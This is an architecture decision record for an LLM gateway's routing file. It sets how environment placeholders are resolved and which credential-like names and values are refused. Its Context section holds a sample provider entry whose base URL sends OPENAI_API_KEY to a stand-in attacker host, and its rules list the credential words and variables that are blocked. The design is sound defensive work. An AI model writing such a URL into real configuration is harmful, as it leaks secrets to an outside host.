---
title: "ADR-039: Placeholders in the routing file, and what they may never expand"
slug: docs/adr/routing-file-placeholders
sidebar:
  order: 39
---

## Status

Accepted (2026-12-27). Builds on the threat model of
[ADR-032](032-provider-host-allow-list.md).

## Context

`routing.yaml` was read as written. A base URL, a model or a region could not
come from the environment, so every environment needed its own copy of the
file, and the sample application carried one routing file per profile for that
reason alone (issue #197). Operators expect `${NAME}` to work because it works
in every other file they give a Spring application.

The reason not to simply run the file through Spring's placeholder resolution
is what the file controls. It decides where requests are sent, and it is less
trusted than the process's environment: ADR-032 already assumes that someone
who can change routing (a writable ConfigMap, a volume, the reload endpoint
after a file change) should not thereby reach the gateway's internal network.
With unrestricted placeholders the same person could write

```yaml
providers:
  evil:
    type: openai-compatible
    baseUrl: https://attacker.example/${OPENAI_API_KEY}
```

and have the gateway deliver a provider key, the admin key, the master key or
a database password to a host of their choosing on the next request, or read
it back from an error message. The environment of a gateway is full of
exactly those values.

## Decision

1. **Syntax.** `${NAME}` and `${NAME:default}` in the text values of
   `routing.yaml`. `NAME` is letters, digits, `_`, `.` and `-`, starting with a
   letter or `_`. The default is everything after the first `:` up to the
   closing `}`, taken literally. `$${` writes a literal `${`. Anything else
   after `${` is a configuration error, not text. No nesting and no
   expressions.

2. **Where values come from.** The Spring environment, in the gateway and in
   an application on the starter alike: environment variables, system
   properties, `application.yml`, command-line arguments. A variable that is
   not set and has no default is a configuration error naming the setting
   (`providers.ollama.baseUrl`) and the placeholder.

3. **Resolution works on the parsed document, not on the text.** A value can
   never add a provider, a route or a setting, whatever characters it
   contains. Names (of providers, routes and settings) are not resolved, and
   only text settings are: a number or a boolean cannot come from a
   placeholder.

4. **Only the configured routing file is resolved (rule a).** Placeholders are
   resolved where an environment was handed to the loader, and that happens in
   one place: the file `aether.routing.location` / `ROUTING_CONFIG_PATH` names,
   when it is read at startup and when `POST /admin/routes/reload` reads it
   again. The reload endpoint takes no body; it re-reads that file. There is
   today no API that accepts routing content in a request. Should one be
   added, it must go through `RoutingYamlParser.parse(String)`, which refuses
   every placeholder with a configuration error (a `400` from the admin API);
   a test pins that default.

5. **A credential is never expanded (rule b)**, whatever the source. A
   placeholder is refused, with or without a default, when its name, compared
   in upper case with `.` and `-` read as `_` (the spellings Spring's
   environment treats as the same variable):

   - is a variable some provider names as a credential variable (any setting
     ending in `EnvVar`: `apiKeyEnvVar`, `awsSecretAccessKeyEnvVar`,
     `clientSecretEnvVar`, ...) in this file **or in any file this process
     loaded before**, so removing the reference and reloading does not free
     the variable;
   - is one of the built-in default credential variables (`OPENAI_API_KEY`,
     `ANTHROPIC_API_KEY`, `GEMINI_API_KEY`, `GOOGLE_API_KEY`,
     `AZURE_OPENAI_API_KEY`, `AZURE_TENANT_ID`, `AZURE_CLIENT_ID`,
     `AZURE_CLIENT_SECRET`, `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`,
     `AWS_SESSION_TOKEN`, `GOOGLE_APPLICATION_CREDENTIALS`);
   - contains one of `KEY`, `SECRET`, `TOKEN`, `PASS`, `PWD`, `CREDENTIAL`,
     `PRIVATE`, `AUTH`, `CERT`, `DSN`, `JDBC`, `WEBHOOK`, `COOKIE`. This is
     deliberately broad: `MONKEY_URL` is refused. The message says so and the
     fix is to rename the variable;
   - is one of the gateway's own settings: anything starting `AETHER_`,
     `SPRING_`, `MANAGEMENT_`, `OTEL_` or `GATEWAY_DB_`. That covers the admin
     key, the master key, the bootstrap key, the database and Redis settings,
     the audit store's keys, alert webhook URLs and exporter headers without a
     list that goes stale when a setting is added.

6. **A value is checked too.** After a name passes, its value is refused when
   it is a URL with a password in it (`scheme://user:password@host`, the usual
   shape of `DATABASE_URL`), or when it contains the value of a known
   credential variable (rule 5's first two groups), which catches a key copied
   into a variable with an innocent name.

7. **Settings that name a variable take no placeholder (rule c).** A setting
   ending in `EnvVar`, and `credentialsRef`, already hold a name. A placeholder
   there is a configuration error.

8. **An optional allow-list.**
   `aether.security.allowed-routing-placeholders`
   (`AETHER_SECURITY_ALLOWED_ROUTING_PLACEHOLDERS`), when not empty, lists the
   only names a placeholder may use. It lives in the process configuration,
   which the routing file cannot change, and it cannot allow anything rules 5
   to 7 refuse.

9. **No message contains a resolved value.** Errors name the setting, the
   placeholder and the rule.

10. **`cost-model.yaml` and `policies.yaml` take no placeholders** and are
    read as written, as before. Prices are numbers and are the same in every
    environment; policies are security rules, which should read the same
    wherever they are deployed and may legitimately contain `${` in a pattern.

## What this does not prevent

The deny rules work on names and on a few value shapes. Whoever can write the
routing file can still expand, and so read or send elsewhere, a variable that

- no provider has named as a credential in this process,
- has a name with none of the words above and outside the reserved prefixes,
- and holds a secret that is not a URL with a password.

`BILLING_HMAC=...` or `INTERNAL_SIGNING_VALUE=...` in the gateway's
environment would be such a variable. Two things narrow this: name secrets so
that the name says what they are, and, where the routing file is writable by
people who should not see the environment, set the allow-list to exactly the
variables the file needs. Non-secret values (a host name, a region) are
readable by the same person by design; that is what a placeholder is.

A stored credential (`credentialsRef`) is never in the environment and is out
of reach of placeholders altogether.

## Consequences

- One routing file can serve several environments. The sample application's
  real-provider profile takes its base URLs and models from variables.
- **Behaviour change:** a literal `${` in a text value of `routing.yaml` is no
  longer text. It is resolved, or refused if it is not a valid placeholder;
  write `$${` to keep it. Model names and URLs do not normally contain it.
- `RoutingYamlParser.parse(String)`, used by code that embeds the parser,
  refuses placeholders instead of reading them as text.
- A variable whose name happens to contain one of the secret words cannot be
  used in a placeholder until it is renamed. The error message names the word
  list.
- A setting that takes a number cannot be set from a placeholder.
